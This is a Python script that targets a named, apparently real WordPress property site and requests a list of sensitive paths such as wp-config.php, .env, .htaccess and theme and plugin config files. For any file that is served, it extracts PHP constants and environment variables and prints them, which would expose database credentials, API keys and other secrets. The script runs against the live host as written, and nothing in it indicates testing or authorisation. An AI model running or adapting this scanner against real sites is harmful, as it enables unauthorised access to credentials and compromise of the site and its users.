#!/usr/bin/env python3
"""
Extract configuration files from plugins and themes
"""

import requests
import re
import json

class ConfigFileExtractor:
    def __init__(self, base_url):
        self.base_url = base_url
        self.session = requests.Session()
        self.configs = {}
        
    def extract_all_configs(self):
        """Extract all configuration files"""
        
        # Common configuration files
        config_files = [
            # WordPress
            'wp-config.php',
            'wp-config-sample.php',
            '.htaccess',
            'php.ini',
            
            # Theme specific
            'wp-content/themes/listivo/style.css',
            'wp-content/themes/listivo/functions.php',
            'wp-content/themes/listivo/config.json',
            'wp-content/themes/listivo/assets/css/style.css',
            
            # Plugin specific
            'wp-content/plugins/listivo-core/config.php',
            'wp-content/plugins/listivo-core/settings.json',
            'wp-content/plugins/contact-form-7/includes/config.php',
            'wp-content/plugins/elementor/elementor.php',
            'wp-content/plugins/elementor/modules/landing-pages/config.php',
            
            # Additional configs
            '.env',
            'config.json',
            'settings.ini',
            'config.yml',
        ]
        
        for config_file in config_files:
            url = f"{self.base_url}/{config_file}"
            
            try:
                response = self.session.get(url, timeout=5)
                if response.status_code == 200:
                    print(f"[+] Found config: {config_file}")
                    
                    # Parse based on file type
                    if config_file.endswith('.json'):
                        try:
                            data = response.json()
                            self.configs[config_file] = data
                            print(f"    Config data: {json.dumps(data, indent=2)[:200]}...")
                        except:
                            self.configs[config_file] = response.text
                    
                    elif config_file.endswith('.php'):
                        # Look for sensitive data
                        if 'define' in response.text or '$' in response.text:
                            self.configs[config_file] = response.text
                            self.extract_php_constants(response.text)
                            
                    elif config_file.endswith('.env'):
                        self.configs[config_file] = response.text
                        self.extract_env_vars(response.text)
                        
                    else:
                        self.configs[config_file] = response.text
                        
            except Exception as e:
                pass
        
        return self.configs
    
    def extract_php_constants(self, php_code):
        """Extract PHP defines and variables"""
        
        constants = {}
        
        # Extract defines
        define_pattern = r"define\(\s*['\"]([^'\"]+)['\"]\s*,\s*['\"]([^'\"]+)['\"]\s*\);"
        for match in re.finditer(define_pattern, php_code):
            constants[match.group(1)] = match.group(2)
            
        # Extract variables
        var_pattern = r"\$([a-zA-Z_][a-zA-Z0-9_]*)\s*=\s*['\"]([^'\"]+)['\"]\s*;"
        for match in re.finditer(var_pattern, php_code):
            constants[f"${match.group(1)}"] = match.group(2)
        
        if constants:
            print(f"    Extracted constants: {len(constants)}")
            for key, value in list(constants.items())[:5]:
                print(f"      - {key}: {value}")
        
        return constants
    
    def extract_env_vars(self, env_content):
        """Extract environment variables"""
        
        env_vars = {}
        
        # Parse .env file
        for line in env_content.split('\n'):
            line = line.strip()
            if line and not line.startswith('#'):
                if '=' in line:
                    key, value = line.split('=', 1)
                    env_vars[key.strip()] = value.strip()
        
        if env_vars:
            print(f"    Environment variables: {len(env_vars)}")
            for key, value in list(env_vars.items())[:5]:
                print(f"      - {key}: {value}")
        
        return env_vars

# Execute extraction
extractor = ConfigFileExtractor("https://www.tysons.co.ke/properties")
configs = extractor.extract_all_configs()

print(f"\n[+] Total Config Files Found: {len(configs)}")
